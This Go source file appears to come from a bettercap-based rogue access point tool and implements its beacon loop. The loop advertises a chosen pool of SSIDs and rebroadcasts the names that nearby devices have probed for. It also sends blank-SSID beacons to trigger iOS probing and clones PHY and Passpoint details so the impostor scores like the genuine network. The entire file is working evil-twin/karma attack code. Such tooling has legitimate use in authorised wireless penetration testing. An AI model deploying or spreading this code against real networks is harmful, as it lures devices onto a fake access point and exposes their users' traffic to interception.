package rogue

import (
	"sort"
	"time"

	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket/layers"
)

// maxBeaconSSIDs caps how many learned SSIDs we keep track of.
const maxTrackedSSIDs = 32

func (ap *RogueAP) beaconLoop() {
	defer ap.wg.Done()

	seq := uint16(0)
	rot := 0
	poolRot := 0
	for ap.isRunning() {
		// base SSID beacon every interval (skipped with an empty base SSID:
		// the attraction set is served then)
		if ap.cfg.SSID != "" {
			ap.sendBeacon(ap.cfg.SSID, seq)
			seq++
		}

		// pool SSIDs, three per interval in round robin: they are chosen on
		// purpose, and full-rate beaconing of a large pool saturates the TX
		// queue (delaying probe responses past the scanners' dwell time)
		if pool := ap.cfg.Pool; len(pool) > 0 {
			for i := 0; i < 3 && i < len(pool); i++ {
				ssid := pool[(poolRot+i)%len(pool)]
				if ssid != ap.cfg.SSID && ap.allowedSSID(ssid) {
					ap.sendBeacon(ssid, seq)
					seq++
				}
			}
			poolRot = (poolRot + 3) % len(pool)
		}

		// recently probed SSIDs are beaconed at full rate: passive scanners
		// only join networks they can see
		for _, ssid := range ap.hotList() {
			if ap.allowedSSID(ssid) {
				ap.sendBeacon(ssid, seq)
				seq++
			}
		}

		// plus ONE learned SSID per interval, round robin (loud behaviour):
		// more than that saturates slow radio TX queues in busy environments
		if ap.cfg.Loud {
			if ssids := ap.globalSSIDs(); len(ssids) > 0 {
				sort.Strings(ssids)
				for i := 0; i < len(ssids); i++ {
					ssid := ssids[(rot+i)%len(ssids)]
					if ssid != ap.cfg.SSID && ap.allowedSSID(ssid) {
						ap.sendBeacon(ssid, seq)
						seq++
						rot = (rot + i + 1) % len(ssids)
						break
					}
				}
			}
		}

		if ap.cfg.Hidden {
			// blank SSID beacon: makes iOS devices probe for hidden networks
			ap.sendBeacon("", seq)
			seq++
		}

		// deliver to sleeping clients right after the TIM-carrying beacons:
		// they wake on their bit and receive what follows
		ap.flushSleeping()

		time.Sleep(100 * time.Millisecond)
	}
}

func (ap *RogueAP) sendBeacon(ssid string, seq uint16) {
	conf := packets.Dot11ApConfig{
		SSID:       ap.displaySSID(ssid),
		BSSID:      ap.cfg.BSSID,
		Channel:    ap.cfg.Channel,
		Encryption: ap.securityFor(ssid) != EncryptionOpen,
		CustomRSN:  ap.rsnIEFor(ssid),
		TIM:        ap.beaconTIM(),
	}
	var extra []*layers.Dot11InformationElement
	if ap.cfg.OWETransition && ssid == ap.cfg.SSID && ap.cfg.Encryption == EncryptionOpen {
		// point OWE-capable clients at the companion BSS
		extra = append(extra, oweTransitionIE(ap.cfg.BSSID, ap.cfg.OWESSID))
	}
	if ap.passpointFor(ssid) {
		// interworking / Hotspot 2.0 advertisement (Passpoint selection)
		extra = append(extra, ap.passpointIEs()...)
	}
	// cloned/synthesized PHY capabilities: score like the real network in
	// client scan-selection (throughput/PHY-generation tie-breaks)
	extra = append(extra, ap.extraIEsFor(ssid)...)
	if err := ap.sendBestEffort(packets.NewDot11Beacon(conf, seq, extra...)); err != nil {
		ap.debug("could not send beacon for %q: %v", ssid, err)
	}
}
